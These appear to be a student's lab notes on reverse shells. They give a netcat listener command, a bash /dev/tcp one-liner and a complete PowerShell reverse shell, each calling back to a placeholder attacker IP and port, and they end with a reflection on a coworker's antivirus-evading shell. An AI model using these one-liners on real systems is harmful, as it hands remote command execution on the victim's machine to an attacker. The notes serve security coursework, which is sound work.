A reverse shell is a shell where the attacker is a listener that makes the victim create a remote connection to the listener, creating a command shell that the attacker can use on the victim. 

### Attacker

NC was used for this week
`nc -nlv -p <port>`

-n: numeric IP address
-l: listens
-v: verbose
-p: port

### Victim

`/bin/bash -i >& /dev/tcp/<attacker ip>/<attacker listening port> 0>&1`


Windows:
`$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`

Replace ATTACKERIP and ATTACKERPORT with attacker's IP and port.


## Reflection

These labs were pretty interesting this week. I had done some work with reverse shells before but taking a deeper dive into them was very interesting. At work, one of my coworkers wrote a reverse shell from scratch which was undetected by antivirus and our monitoring software. I'm curious how the shell you provided for us functions, so I might be able to write my own.